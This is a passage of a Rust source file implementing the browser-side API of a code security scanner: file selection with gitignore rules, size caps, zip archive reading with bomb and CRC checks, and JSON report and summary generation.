//! Plain Rust API of the web build (M6W, ADR 0011), tested natively.
//!
//! Every function takes and returns JSON text, so [`crate`]'s
//! `#[wasm_bindgen]` wrappers stay one line each. Nothing here touches a
//! filesystem or the network: the browser hands over a listing, then the
//! bytes of each selected file.

use std::collections::{BTreeMap, BTreeSet, HashSet};
use std::ffi::OsStr;
use std::fmt;
use std::path::PathBuf;

use serde::Deserialize;
use serde_json::{Value, json};
use zwei_code::context::{self, Context, ContextError};
use zwei_code::select::{
    self as walk_rules, Entry, Kind, WalkOpts, classify, is_binary, is_pruned_dir,
};
use zwei_code::{
    LeftOut, NOT_UTF8_REASON, ScanOpts, TOO_LARGE_REASON, UNREADABLE_REASON, dependencies,
    open_commands, repo_checks, rls, rules::embedded_rules, scan_files,
    scan_files_with_dependency_facts, workflows,
};
use zwei_core::coverage::{
    ARCHIVE_DUPLICATE_NAME, ARCHIVE_UNREADABLE, NOT_UTF8, TOO_LARGE, UNREADABLE,
};
use zwei_core::report::markdown::to_markdown;
use zwei_core::summary::{EXPOSURES, SEVERITIES, matrix, scores, top_outside};
use zwei_core::{
    Area, Category, Coverage, CoverageState, Finding, Lang, MissedFile, Report, SkippedFiles,
    Target, counts,
};

use crate::zip;

/// Most files the web build scans; more means "use the CLI" (ADR 0011).
pub const MAX_FILES: usize = 20_000;
/// Most bytes, summed over the selected files, the web build scans: 200 MB.
pub const MAX_TOTAL_BYTES: u64 = 200 * 1024 * 1024;
/// Findings listed in [`summary`]'s `top_outside`.
pub const TOP_OUTSIDE: usize = 5;
/// Target path of a Report built in the browser: the picked folder's
/// relative root.
const ROOT: &str = ".";
/// Root ignore file for `zwei-ignore` suppression.
const ZWEIIGNORE: &str = ".zweiignore";

/// Why an API call failed.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ApiError {
    /// The selection is over [`MAX_FILES`] or [`MAX_TOTAL_BYTES`]: the page
    /// tells the user to run the CLI. Code `use_cli`.
    UseCli { files: usize, bytes: u64 },
    /// Malformed JSON, an unknown language or paste kind. Code `bad_input`.
    BadInput(String),
    /// The scan itself failed (a Rule did not load). Code `scan`.
    Scan(String),
}

impl ApiError {
    /// Stable machine-readable code: `use_cli`, `bad_input`, or `scan`.
    pub fn code(&self) -> &'static str {
        match self {
            ApiError::UseCli { .. } => "use_cli",
            ApiError::BadInput(_) => "bad_input",
            ApiError::Scan(_) => "scan",
        }
    }

    /// `{"error": <code>, "message": …}`, plus `max_files`, `max_bytes`,
    /// `files` and `bytes` for `use_cli`. Thrown as the JS error value.
    pub fn to_json(&self) -> String {
        let mut body = json!({ "error": self.code(), "message": self.to_string() });
        if let ApiError::UseCli { files, bytes } = self {
            body["files"] = json!(files);
            body["bytes"] = json!(bytes);
            body["max_files"] = json!(MAX_FILES);
            body["max_bytes"] = json!(MAX_TOTAL_BYTES);
        }
        body.to_string()
    }
}

impl fmt::Display for ApiError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            ApiError::UseCli { files, bytes } => write!(
                f,
                "too large for the browser ({files} files, {bytes} bytes; limit {MAX_FILES} files or {MAX_TOTAL_BYTES} bytes): use the CLI"
            ),
            ApiError::BadInput(m) => write!(f, "bad input: {m}"),
            ApiError::Scan(m) => write!(f, "scan failed: {m}"),
        }
    }
}

impl std::error::Error for ApiError {}

/// `"en"` or `"id"`.
pub fn parse_lang(lang: &str) -> Result<Lang, ApiError> {
    match lang {
        "en" => Ok(Lang::En),
        "id" => Ok(Lang::Id),
        other => Err(ApiError::BadInput(format!("unknown language {other:?}"))),
    }
}

fn bad_json(what: &str, e: serde_json::Error) -> ApiError {
    ApiError::BadInput(format!("{what}: {e}"))
}

fn parse_report(report_json: &str) -> Result<Report, ApiError> {
    serde_json::from_str::<Report>(report_json)
        .map(Report::upgraded)
        .map_err(|e| bad_json("report", e))
}

fn to_json<T: serde::Serialize>(value: &T) -> String {
    // Report, Finding and serde_json::Value always serialize.
    serde_json::to_string(value).unwrap_or_default()
}

/// Clock for Reports: `Date.now()` on wasm32, where `SystemTime` panics;
/// the system clock elsewhere.
fn default_clock() -> Option<fn() -> u64> {
    #[cfg(target_arch = "wasm32")]
    {
        Some(crate::date_now_secs)
    }
    #[cfg(not(target_arch = "wasm32"))]
    {
        None
    }
}

fn check_cap(files: usize, bytes: u64) -> Result<(), ApiError> {
    if files > MAX_FILES || bytes > MAX_TOTAL_BYTES {
        return Err(ApiError::UseCli { files, bytes });
    }
    Ok(())
}

#[derive(Deserialize)]
struct ListingEntry {
    path: String,
    size: u64,
}

#[derive(Deserialize)]
struct IgnoreFile {
    dir: String,
    text: String,
}

/// Picks the files to scan from a listing with the CLI walk rules
/// ([`zwei_code::select::select`]), then applies the web cap.
///
/// `listing_json` is `[{"path": "src/a.js", "size": 12}, …]`, paths relative
/// to the picked folder with `/`. `ignores_json` is
/// `[{"dir": "", "text": "<.gitignore>"}, …]` (see `select` for `dir`).
/// `gitmodules` is the text of the root `.gitmodules`, if any.
///
/// Returns `{"files": [paths, sorted], "total_bytes": n,
/// "too_large": [{"path": …, "size": …}], "depth_limit": bool, "git_root": bool,
/// "nested_repos": [paths], "left_out": [{"path": …, "size": …}]}`.
/// More than [`MAX_FILES`] files or [`MAX_TOTAL_BYTES`] bytes **after** the
/// walk rules is [`ApiError::UseCli`].
pub fn select(
    listing_json: &str,
    ignores_json: &str,
    gitmodules: &str,
) -> Result<String, ApiError> {
    let listing: Vec<ListingEntry> =
        serde_json::from_str(listing_json).map_err(|e| bad_json("listing", e))?;
    let ignores: Vec<IgnoreFile> =
        serde_json::from_str(ignores_json).map_err(|e| bad_json("ignores", e))?;
    let entries: Vec<Entry> = listing
        .iter()
        .map(|e| Entry {
            path: PathBuf::from(&e.path),
            size: e.size,
        })
        .collect();
    let sizes: BTreeMap<&str, u64> = listing.iter().map(|e| (e.path.as_str(), e.size)).collect();
    let ignores: Vec<(String, String)> = ignores.into_iter().map(|i| (i.dir, i.text)).collect();

    let selection = walk_rules::select(
        &entries,
        &ignores,
        (!gitmodules.is_empty()).then_some(gitmodules),
        &WalkOpts::default(),
    );
    let mut files: Vec<String> = selection
        .files
        .iter()
        .map(|p| p.to_string_lossy().into_owned())
        .collect();
    files.extend(
        selection
            .dirs
            .iter()
            .map(|p| p.to_string_lossy().into_owned()),
    );
    files.sort();
    let total_bytes = files
        .iter()
        .map(|p| sizes.get(p.as_str()).copied().unwrap_or(0))
        .fold(0u64, u64::saturating_add);
    check_cap(files.len(), total_bytes)?;

    let too_large: Vec<Value> = selection
        .too_large
        .iter()
        .map(|e| {
            json!({
                "path": e.path.to_string_lossy(),
                "size": e.size,
            })
        })
        .collect();
    let nested_repos: Vec<String> = selection
        .nested_repos
        .iter()
        .map(|p| p.to_string_lossy().into_owned())
        .collect();
    let selected_paths: HashSet<&str> = selection
        .files
        .iter()
        .chain(selection.too_large.iter().map(|e| &e.path))
        .filter_map(|path| path.to_str())
        .collect();
    let mut left_out_entries: Vec<Entry> = selection.left_out.clone();
    let mut left_out_seen: HashSet<String> = left_out_entries
        .iter()
        .map(|e| e.path.to_string_lossy().into_owned())
        .collect();
    for item in &listing {
        if dependencies::is_lockfile_path(&item.path)
            && !selected_paths.contains(item.path.as_str())
            && left_out_seen.insert(item.path.clone())
        {
            left_out_entries.push(Entry {
                path: PathBuf::from(&item.path),
                size: item.size,
            });
        }
    }
    left_out_entries.sort_by(|a, b| a.path.cmp(&b.path));
    let left_out: Vec<Value> = left_out_entries
        .iter()
        .map(|e| {
            json!({
                "path": e.path.to_string_lossy(),
                "size": e.size,
            })
        })
        .collect();
    Ok(json!({
        "files": files,
        "total_bytes": total_bytes,
        "too_large": too_large,
        "depth_limit": selection.depth_limit,
        "git_root": listing.iter().any(|e| is_root_git(&e.path)),
        "nested_repos": nested_repos,
        "left_out": left_out,
    })
    .to_string())
}

/// True for the `.git` entry of the root itself, or a path below it.
fn is_root_git(path: &str) -> bool {
    path == ".git" || path.starts_with(".git/")
}

/// Collects the selected files one at a time, then scans them with
/// [`scan_files`], exactly as the CLI does after its walk.
pub struct Scanner {
    lang: Lang,
    clock: Option<fn() -> u64>,
    files: BTreeMap<String, String>,
    left_out: BTreeMap<String, Result<String, &'static str>>,
    nested_repos: BTreeSet<PathBuf>,
    skipped: SkippedFiles,
    missed: Vec<MissedFile>,
    seen: BTreeSet<String>,
    counted: BTreeSet<String>,
    depth_limit: bool,
    is_git_root: bool,
    has_agent_history_trace: bool,
    added: usize,
    bytes: u64,
    present_paths: BTreeSet<String>,
    context: Option<Result<Context, ContextError>>,
}

impl Scanner {
    /// A scanner whose Findings carry Rule text in `lang` (`"en"`/`"id"`).
    pub fn new(lang: &str) -> Result<Scanner, ApiError> {
        Ok(Scanner {
            lang: parse_lang(lang)?,
            clock: default_clock(),
            files: BTreeMap::new(),
            left_out: BTreeMap::new(),
            nested_repos: BTreeSet::new(),
            skipped: SkippedFiles::default(),
            missed: Vec::new(),
            seen: BTreeSet::new(),
            counted: BTreeSet::new(),
            depth_limit: false,
            is_git_root: false,
            has_agent_history_trace: false,
            added: 0,
            bytes: 0,
            present_paths: BTreeSet::new(),
            context: None,
        })
    }

    /// Records a repo-root fact from a path the page handed over, even when
    /// the file is skipped or pruned before `files` sees it.
    fn note_path(&mut self, path: &str) {
        self.present_paths.insert(path.to_string());
        if is_root_git(path) || path == ".gitignore" {
            self.is_git_root = true;
        }
        if repo_checks::is_agent_history_trace(path) {
            self.has_agent_history_trace = true;
        }
    }

    /// Like [`Scanner::new`] with a fixed clock (Unix seconds).
    pub fn with_clock(lang: &str, clock: fn() -> u64) -> Result<Scanner, ApiError> {
        let mut scanner = Scanner::new(lang)?;
        scanner.clock = Some(clock);
        Ok(scanner)
    }

    /// Sets the `[context]` section from the raw bytes of the root
    /// `zwei.toml`. It does not count as a scanned file. A refused file makes
    /// [`Scanner::finish`] return [`ApiError::BadInput`].
    pub fn add_context(&mut self, bytes: &[u8]) -> Result<(), ApiError> {
        self.set_context(bytes);
        Ok(())
    }

    /// Marks the root `zwei.toml` as unreadable, like
    /// [`Scanner::add_unreadable_file`] for an open-command file. [`Scanner::finish`]
    /// refuses the scan with the CLI's message instead of treating the file as
    /// absent.
    pub fn refuse_context(&mut self, reason: &str) -> Result<(), ApiError> {
        self.context = Some(Err(ContextError::Read(reason.to_string())));
        Ok(())
    }

    /// Keeps at most [`context::MAX_BYTES`] + 1 bytes, so an oversized file is
    /// refused by the shared parser without holding it all in memory.
    fn set_context(&mut self, bytes: &[u8]) {
        let keep = usize::try_from(context::MAX_BYTES.saturating_add(1)).unwrap_or(usize::MAX);
        let bounded = bytes.get(..keep).unwrap_or(bytes);
        self.context = Some(context::parse(bounded));
    }

    /// Records a nested git repository below the root that `select` left out.
    /// It does not count as a scanned file.
    pub fn add_nested_repo(&mut self, path: &str) -> Result<(), ApiError> {
        self.note_path(path);
        self.nested_repos.insert(PathBuf::from(path));
        Ok(())
    }

    /// Records one of the root open-command files that `select` left out and
    /// the page could not read. It gets the CLI's fixed `unreadable` reason
    /// and does not count as a scanned file.
    pub fn add_unreadable_file(&mut self, path: &str) -> Result<(), ApiError> {
        self.note_path(path);
        if self.files.contains_key(path) {
            return Ok(());
        }
        self.left_out
            .insert(path.to_string(), Err(UNREADABLE_REASON));
        Ok(())
    }

    /// Records one of the root open-command files that `select` left out.
    /// `size` is its size in bytes; when it is over the walk limit the bytes
    /// are not needed and `bytes` may be empty. It does not count as a
    /// scanned file.
    pub fn add_left_out_file(
        &mut self,
        path: &str,
        size: u64,
        bytes: &[u8],
    ) -> Result<(), ApiError> {
        self.note_path(path);
        if self.files.contains_key(path) {
            return Ok(());
        }
        let max = WalkOpts::default().max_file_bytes;
        let read = if size > max || bytes.len() as u64 > max {
            Err(TOO_LARGE_REASON)
        } else {
            String::from_utf8(bytes.to_vec()).map_err(|_| NOT_UTF8_REASON)
        };
        self.left_out.insert(path.to_string(), read);
        Ok(())
    }

    fn record_open_command(&mut self, path: &str, bytes: &[u8]) {
        if self.files.contains_key(path) {
            return;
        }
        let read = String::from_utf8(bytes.to_vec()).map_err(|_| NOT_UTF8_REASON);
        self.left_out.insert(path.to_string(), read);
    }

    /// Records a selected file over 1 MiB with its first 8 KiB. Binary files
    /// only count in `binary`; text is `too_large` and missed. It does not
    /// count towards the cap.
    pub fn add_large_file(&mut self, path: &str, head: &[u8]) -> Result<(), ApiError> {
        self.note_path(path);
        if !self.counted.insert(path.to_string()) {
            return Ok(());
        }
        if is_binary(head) {
            self.skipped.binary += 1;
        } else {
            self.skipped.too_large += 1;
            self.missed.push(MissedFile {
                path: path.to_string(),
                reason: TOO_LARGE.to_string(),
            });
        }
        if open_commands::OPEN_COMMAND_PATHS.contains(&path) {
            self.left_out
                .entry(path.to_string())
                .or_insert(Err(TOO_LARGE_REASON));
        }
        Ok(())
    }

    /// Records a selected file the browser could not read. It does not count
    /// towards the cap.
    pub fn add_unread_file(&mut self, path: &str) -> Result<(), ApiError> {
        self.note_path(path);
        if !self.counted.insert(path.to_string()) {
            return Ok(());
        }
        self.skipped.unreadable += 1;
        self.missed.push(MissedFile {
            path: path.to_string(),
            reason: UNREADABLE.to_string(),
        });
        if open_commands::OPEN_COMMAND_PATHS.contains(&path) {
            self.left_out
                .entry(path.to_string())
                .or_insert(Err(UNREADABLE_REASON));
        }
        Ok(())
    }

    /// Records that a selected file lies below the walk depth limit. It does
    /// not count towards the cap.
    pub fn set_depth_limit(&mut self) {
        self.depth_limit = true;
    }

    /// Records that `select` saw `.git` in the root: it is pruned, so no other
    /// call names it.
    pub fn set_git_root(&mut self) {
        self.is_git_root = true;
    }

    /// Adds one file (`path` relative to the root, with `/`). Every call
    /// counts towards the cap ([`ApiError::UseCli`] once over it). Files
    /// over 1 MiB, binary, minified, or not UTF-8, and a path given twice,
    /// are skipped and counted in the Report's Coverage, as in the CLI walk.
    /// For the two root open-command files, a skipped file is also kept as
    /// left out so it is never lost.
    ///
    /// A root `zwei.toml` also sets the `[context]` section from its raw
    /// bytes, before the file is classified. Only this exact path;
    /// `sub/zwei.toml` is an ordinary file.
    pub fn add_file(&mut self, path: &str, bytes: &[u8]) -> Result<(), ApiError> {
        let len = u64::try_from(bytes.len()).unwrap_or(u64::MAX);
        let added = self.added + 1;
        let total = self.bytes.saturating_add(len);
        check_cap(added, total)?;
        self.added = added;
        self.bytes = total;
        self.note_path(path);

        if path == "zwei.toml" {
            self.set_context(bytes);
        }
        if !self.seen.insert(path.to_string()) || self.files.contains_key(path) {
            self.skipped.duplicate += 1;
            return Ok(());
        }
        self.counted.insert(path.to_string());
        let open_command = open_commands::OPEN_COMMAND_PATHS.contains(&path);
        if len > WalkOpts::default().max_file_bytes {
            if is_binary(bytes) {
                self.skipped.binary += 1;
            } else {
                self.skipped.too_large += 1;
                self.missed.push(MissedFile {
                    path: path.to_string(),
                    reason: TOO_LARGE.to_string(),
                });
            }
            if open_command {
                self.left_out
                    .insert(path.to_string(), Err(TOO_LARGE_REASON));
            }
            return Ok(());
        }
        match classify(bytes) {
            Kind::Text(text) => {
                self.files.insert(path.to_string(), text);
                self.left_out.remove(path);
            }
            Kind::Binary => {
                self.skipped.binary += 1;
                if open_command {
                    self.record_open_command(path, bytes);
                }
            }
            Kind::Minified => {
                self.skipped.minified += 1;
                if open_command {
                    self.record_open_command(path, bytes);
                }
            }
            Kind::NotUtf8 => {
                self.skipped.unreadable += 1;
                self.missed.push(MissedFile {
                    path: path.to_string(),
                    reason: NOT_UTF8.to_string(),
                });
                if open_command {
                    self.left_out.insert(path.to_string(), Err(NOT_UTF8_REASON));
                }
            }
        }
        Ok(())
    }

    /// Adds every selected file of a `.zip` archive (M6W, ADR 0011).
    ///
    /// The archive is parsed by [`crate::zip`]; entries the reader dropped
    /// count only where the walk would go, through [`select`] with the
    /// archive's `.gitignore` files. Each selected entry is inflated with the
    /// 1 MiB per-file cap and classified like [`Scanner::add_file`]. More
    /// than [`MAX_FILES`] selected entries or [`MAX_TOTAL_BYTES`]
    /// uncompressed bytes is [`ApiError::UseCli`]; a malformed archive is
    /// [`ApiError::BadInput`].
    pub fn add_zip(&mut self, bytes: &[u8]) -> Result<(), ApiError> {
        let archive = zip::read(bytes).map_err(|e| ApiError::BadInput(format!("zip: {e}")))?;

        // `select` prunes `.git` and the walk skips unreadable files, so
        // record repo facts from every entry the archive names.
        for entry in &archive.entries {
            self.note_path(&entry.path);
        }
        for dropped in &archive.dropped {
            self.note_path(&dropped.path);
        }

        // The root `zwei.toml`, after `zip::read` stripped a common top
        // folder. It applies even when `.gitignore` later leaves it out of
        // the selection, as the CLI reads it from disk in that case too.
        if let Some(entry) = archive
            .entries
            .iter()
            .rev()
            .find(|entry| entry.path == "zwei.toml")
        {
            match entry.data(bytes) {
                Ok(data) => self.set_context(&data),
                Err(zip::ExtractError::TooLarge) => {
                    self.context = Some(Err(ContextError::TooLarge));
                }
                Err(zip::ExtractError::Bomb) => {
                    self.context = Some(Err(ContextError::Read(
                        "compression ratio over 100:1".to_string(),
                    )));
                }
                Err(zip::ExtractError::Crc) => {
                    self.context = Some(Err(ContextError::Read("CRC mismatch".to_string())));
                }
                Err(zip::ExtractError::Corrupt) => {
                    self.context = Some(Err(ContextError::Read("corrupt entry".to_string())));
                }
            }
        } else if let Some(skip) = archive.context_skipped {
            self.context = Some(Err(ContextError::Read(skip.reason().to_string())));
        }

        let opts = WalkOpts::default();
        let gitmodules = archive
            .entries
            .iter()
            .rev()
            .find(|entry| entry.path == ".gitmodules")
            .and_then(|entry| {
                if entry.size > opts.max_file_bytes {
                    return None;
                }
                String::from_utf8(entry.data(bytes).ok()?).ok()
            });
        let mut ignores: Vec<(String, String)> = Vec::new();
        let mut ignore_bytes = 0u64;
        for entry in &archive.entries {
            if under_blocked_folder(&entry.path, &archive.blocked_open_command_folders) {
                continue;
            }
            let Some(dir) = ignore_dir(&entry.path) else {
                continue;
            };
            let Some(base) = ignore_base(&entry.path) else {
                continue;
            };
            if entry.size > zip::MAX_FILE_BYTES || entry.size > opts.max_file_bytes {
                continue;
            }
            let parts: Vec<&str> = base.split('/').filter(|p| !p.is_empty()).collect();
            if parts.len() >= opts.max_depth
                || parts.iter().any(|part| is_pruned_dir(OsStr::new(part)))
            {
                continue;
            }
            ignore_bytes = ignore_bytes.saturating_add(entry.size);
            if ignore_bytes > MAX_TOTAL_BYTES {
                return Err(ApiError::UseCli {
                    files: 0,
                    bytes: ignore_bytes,
                });
            }
            if let Ok(data) = entry.data(bytes)
                && let Ok(text) = String::from_utf8(data)
            {
                ignores.push((dir, text));
            }
        }

        let mut active: BTreeMap<String, &zip::Entry> = BTreeMap::new();
        let mut hidden: Vec<String> = Vec::new();
        let mut candidates: Vec<DroppedCandidate> = Vec::new();
        for entry in &archive.entries {
            if under_blocked_folder(&entry.path, &archive.blocked_open_command_folders) {
                candidates.push(DroppedCandidate {
                    path: entry.path.clone(),
                    kind: DroppedKind::Archive,
                    always: false,
                });
                continue;
            }
            if active.insert(entry.path.clone(), entry).is_some() {
                hidden.push(entry.path.clone());
            }
        }
        for path in hidden {
            candidates.push(DroppedCandidate {
                path,
                kind: DroppedKind::DuplicateName,
                always: false,
            });
        }
        for dropped in &archive.dropped {
            candidates.push(DroppedCandidate {
                path: dropped.path.clone(),
                kind: if dropped.symlink {
                    DroppedKind::Symlink
                } else {
                    DroppedKind::Archive
                },
                always: dropped.always,
            });
        }

        let mut listed: HashSet<String> = active.keys().cloned().collect();
        let mut listing: Vec<Entry> = active
            .values()
            .map(|entry| Entry {
                path: PathBuf::from(&entry.path),
                size: entry.size,
            })
            .collect();
        for candidate in &candidates {
            if candidate.always || !listed.insert(candidate.path.clone()) {
                continue;
            }
            listing.push(Entry {
                path: PathBuf::from(&candidate.path),
                size: 0,
            });
        }
        for marker in &archive.nested_repo_markers {
            if listed.insert(marker.clone()) {
                listing.push(Entry {
                    path: PathBuf::from(marker),
                    size: 0,
                });
            }
        }
        let selection = walk_rules::select(&listing, &ignores, gitmodules.as_deref(), &opts);
        if selection.depth_limit {
            self.depth_limit = true;
        }
        self.nested_repos
            .extend(selection.nested_repos.iter().cloned());

        let mut reachable: HashSet<String> = HashSet::new();
        for path in &selection.files {
            reachable.insert(path.to_string_lossy().into_owned());
        }
        for item in &selection.too_large {
            reachable.insert(item.path.to_string_lossy().into_owned());
        }
        for candidate in candidates {
            if !candidate.always && !reachable.contains(&candidate.path) {
                continue;
            }
            match candidate.kind {
                DroppedKind::Symlink => self.skipped.symlink += 1,
                DroppedKind::Archive => {
                    self.skipped.archive += 1;
                    self.missed.push(MissedFile {
                        path: candidate.path,
                        reason: ARCHIVE_UNREADABLE.to_string(),
                    });
                }
                DroppedKind::DuplicateName => {
                    self.skipped.archive += 1;
                    self.missed.push(MissedFile {
                        path: candidate.path,
                        reason: ARCHIVE_DUPLICATE_NAME.to_string(),
                    });
                }
            }
        }

        let mut selected: Vec<&zip::Entry> = Vec::new();
        for path in &selection.files {
            let key = path.to_string_lossy();
            if let Some(entry) = active.get(key.as_ref()) {
                selected.push(*entry);
            }
        }

        for item in &selection.too_large {
            let key = item.path.to_string_lossy();
            let Some(entry) = active.get(key.as_ref()) else {
                continue;
            };
            let open_command = open_commands::OPEN_COMMAND_PATHS.contains(&entry.path.as_str());
            if !self.counted.insert(entry.path.clone()) {
                if open_command {
                    self.left_out
                        .entry(entry.path.clone())
                        .or_insert(Err(TOO_LARGE_REASON));
                }
                continue;
            }
            match entry.head(bytes) {
                Ok(head) => {
                    if is_binary(&head) {
                        self.skipped.binary += 1;
                    } else {
                        self.skipped.too_large += 1;
                        self.missed.push(MissedFile {
                            path: entry.path.clone(),
                            reason: TOO_LARGE.to_string(),
                        });
                    }
                }
                Err(_) => {
                    self.skipped.archive += 1;
                    self.missed.push(MissedFile {
                        path: entry.path.clone(),
                        reason: ARCHIVE_UNREADABLE.to_string(),
                    });
                }
            }
            if open_command {
                self.left_out
                    .entry(entry.path.clone())
                    .or_insert(Err(TOO_LARGE_REASON));
            }
        }

        let total_bytes = selected
            .iter()
            .map(|e| e.size)
            .fold(0u64, u64::saturating_add);
        let added = self.added + selected.len();
        let total = self.bytes.saturating_add(total_bytes);
        check_cap(added, total)?;
        self.added = added;
        self.bytes = total;

        for entry in selected {
            let open_command = open_commands::OPEN_COMMAND_PATHS.contains(&entry.path.as_str());
            if self.files.contains_key(&entry.path) {
                self.skipped.duplicate += 1;
                continue;
            }
            self.counted.insert(entry.path.clone());
            match entry.data(bytes) {
                Ok(data) => match classify(&data) {
                    Kind::Text(text) => {
                        self.files.insert(entry.path.clone(), text);
                        self.left_out.remove(&entry.path);
                    }
                    Kind::Binary => {
                        self.skipped.binary += 1;
                        if open_command {
                            self.record_open_command(&entry.path, &data);
                        }
                    }
                    Kind::Minified => {
                        self.skipped.minified += 1;
                        if open_command {
                            self.record_open_command(&entry.path, &data);
                        }
                    }
                    Kind::NotUtf8 => {
                        self.skipped.unreadable += 1;
                        self.missed.push(MissedFile {
                            path: entry.path.clone(),
                            reason: NOT_UTF8.to_string(),
                        });
                        if open_command {
                            self.left_out
                                .insert(entry.path.clone(), Err(NOT_UTF8_REASON));
                        }
                    }
                },
                Err(zip::ExtractError::TooLarge) => {
                    self.skipped.too_large += 1;
                    self.missed.push(MissedFile {
                        path: entry.path.clone(),
                        reason: TOO_LARGE.to_string(),
                    });
                    if open_command {
                        self.left_out
                            .insert(entry.path.clone(), Err(TOO_LARGE_REASON));
                    }
                }
                Err(_) => {
                    self.skipped.archive += 1;
                    self.missed.push(MissedFile {
                        path: entry.path.clone(),
                        reason: ARCHIVE_UNREADABLE.to_string(),
                    });
                    if open_command {
                        self.left_out.insert(entry.path.clone(), Err("unreadable"));
                    }
                }
            }
        }

        for item in &selection.left_out {
            let key = item.path.to_string_lossy().into_owned();
            if self.files.contains_key(&key) {
                continue;
            }
            if item.size > opts.max_file_bytes {
                self.left_out.insert(key, Err(TOO_LARGE_REASON));
                continue;
            }
            let Some(entry) = active.get(key.as_str()) else {
                continue;
            };
            match entry.data(bytes) {
                Ok(data) => {
                    let read = String::from_utf8(data).map_err(|_| NOT_UTF8_REASON);
                    self.left_out.insert(key, read);
                }
                Err(zip::ExtractError::TooLarge) => {
                    self.left_out.insert(key, Err(TOO_LARGE_REASON));
                }
                Err(_) => {
                    self.left_out.insert(key, Err("unreadable"));
                }
            }
        }

        for dropped in &archive.open_commands_skipped {
            if self.files.contains_key(&dropped.path)
                || matches!(self.left_out.get(&dropped.path), Some(Ok(_)))
            {
                continue;
            }
            self.left_out
                .insert(dropped.path.clone(), Err(dropped.reason.reason()));
        }
        Ok(())
    }

    /// Scans every added text file (sorted by path; the root `.zweiignore`
    /// also applies as suppression), applies the `[context]` once after the
    /// scan, and returns the Report as JSON.
    ///
    /// A refused `zwei.toml` makes this return [`ApiError::BadInput`] with
    /// the CLI's message; the scan does not continue as if it were absent.
    pub fn finish(self) -> Result<String, ApiError> {
        let Scanner {
            lang,
            clock,
            files,
            left_out,
            nested_repos,
            skipped,
            missed,
            depth_limit,
            is_git_root,
            has_agent_history_trace,
            present_paths,
            context: context_input,
            ..
        } = self;
        let ctx = match context_input {
            Some(Ok(ctx)) => ctx,
            Some(Err(err)) => return Err(ApiError::BadInput(err.to_string())),
            None => Context::default(),
        };
        let zweiignore = files.get(ZWEIIGNORE).cloned();
        let opts = ScanOpts {
            lang,
            clock,
            ..ScanOpts::default()
        };
        let left_out: Vec<LeftOut> = left_out.into_iter().collect();
        let nested_repos: Vec<PathBuf> = nested_repos.into_iter().collect();
        let coverage = Coverage::new(skipped, false, depth_limit, missed);
        let facts = repo_checks::RepoRootFacts {
            is_git_root: Some(is_git_root),
            has_agent_history_trace: Some(has_agent_history_trace),
        };
        let dependency_facts = dependencies::DependencyFacts {
            left_out_paths: present_paths.into_iter().collect(),
            limit_reached: depth_limit,
        };
        let mut report = scan_files_with_dependency_facts(
            files,
            left_out,
            nested_repos,
            codebase_with_coverage(ROOT, coverage),
            facts,
            dependency_facts,
            zweiignore.as_deref(),
            &opts,
            &mut |_| {},
        )
        .map_err(|e| ApiError::Scan(e.to_string()))?;
        context::apply(&mut report, ctx);
        Ok(to_json(&report))
    }
}

enum DroppedKind {
    Archive,
    DuplicateName,
    Symlink,
}

struct DroppedCandidate {
    path: String,
    kind: DroppedKind,
    always: bool,
}

/// True when `path` sits below one of the root open-command folders that
/// [`zip::read`] found to be not a regular directory.
fn under_blocked_folder(path: &str, folders: &[String]) -> bool {
    folders.iter().any(|folder| {
        path.strip_prefix(folder.as_str())
            .is_some_and(|rest| rest.starts_with('/'))
    })
}

/// The `(dir, text)` directory for a `.gitignore` or
/// `.git/info/exclude` entry inside an archive, as `select` expects.
fn ignore_dir(path: &str) -> Option<String> {
    if path == ".gitignore" {
        return Some(String::new());
    }
    if let Some(dir) = path.strip_suffix("/.gitignore") {
        return Some(dir.to_string());
    }
    if path == ".git/info/exclude" {
        return Some(".git/info".to_string());
    }
    path.strip_suffix("/.git/info/exclude")
        .map(|repo| format!("{repo}/.git/info"))
}

/// The directory an ignore entry's patterns start from: its own directory
/// for `.gitignore`, or the repository root for `.git/info/exclude`.
fn ignore_base(path: &str) -> Option<&str> {
    if let Some(repo) = path.strip_suffix("/.git/info/exclude") {
        return Some(repo);
    }
    if path == ".git/info/exclude" || path == ".gitignore" {
        return Some("");
    }
    path.strip_suffix("/.gitignore")
}

fn codebase_with_coverage(path: &str, coverage: Coverage) -> Target {
    Target::Codebase {
        path: path.to_string(),
        git_commit: None,
        files_scanned: 0,
        coverage,
    }
}

fn complete_coverage() -> Coverage {
    Coverage::new(SkippedFiles::default(), false, false, Vec::new())
}

/// The executive summary of a Report, from the same functions as the
/// Markdown report:
///
/// `{"exposures": [...], "severities": [...], "matrix": [[n; 5]; 5],
///   "top_outside": [Finding; ≤ 5], "counts": {...}, "scores": {"code": n}}`.
///
/// `matrix` rows follow `exposures`, columns `severities`; only `fail`
/// Findings count. `counts` holds Findings per status plus, among `fail`
/// ones, per severity and `outside`/`inside`.
pub fn summary(report_json: &str) -> Result<String, ApiError> {
    let report = parse_report(report_json)?;
    let findings = &report.findings;
    let c = counts(findings);
    let mut score_map = serde_json::Map::new();
    for (area, score) in scores(findings) {
        score_map.insert(area_key(area).to_string(), json!(score));
    }
    Ok(json!({
        "exposures": EXPOSURES,
        "severities": SEVERITIES,
        "matrix": matrix(findings),
        "top_outside": top_outside(findings, TOP_OUTSIDE),
        "counts": {
            "pass": c.status.pass,
            "fail": c.status.fail,
            "info": c.status.info,
            "skipped": c.status.skipped,
            "error": c.status.error,
            "critical": c.failed.critical,
            "high": c.failed.high,
            "medium": c.failed.medium,
            "low": c.failed.low,
            "info_fail": c.failed.info,
            "outside": c.failed.outside,
            "inside": c.failed.inside,
        },
        "scores": score_map,
    })
    .to_string())
}

/// The serde name of an Area.
fn area_key(area: Area) -> String {
    serde_json::to_value(area)
        .ok()
        .and_then(|v| v.as_str().map(str::to_string))
        .unwrap_or_default()
}

/// The Markdown report, from the CLI's generator. No SARIF in the web build.
pub fn markdown(report_json: &str, lang: &str) -> Result<String, ApiError> {
    let lang = parse_lang(lang)?;
    Ok(to_markdown(&parse_report(report_json)?, lang))
}

/// The Coverage of a Report for the page, with its text and missed files in
/// `lang`: `{"state", "text", "missed": [{"path", "reason"}]}`.
pub fn coverage(report_json: &str, lang: &str) -> Result<String, ApiError> {
    let lang = parse_lang(lang)?;
    let report = parse_report(report_json)?;
    let coverage = report
        .targets
        .iter()
        .find_map(|target| match target {
            Target::Codebase { coverage, .. } => Some(coverage.clone()),
            _ => None,
        })
        .unwrap_or_default();
    let state = match coverage.state {
        CoverageState::Complete => "complete",
        CoverageState::Partial => "partial",
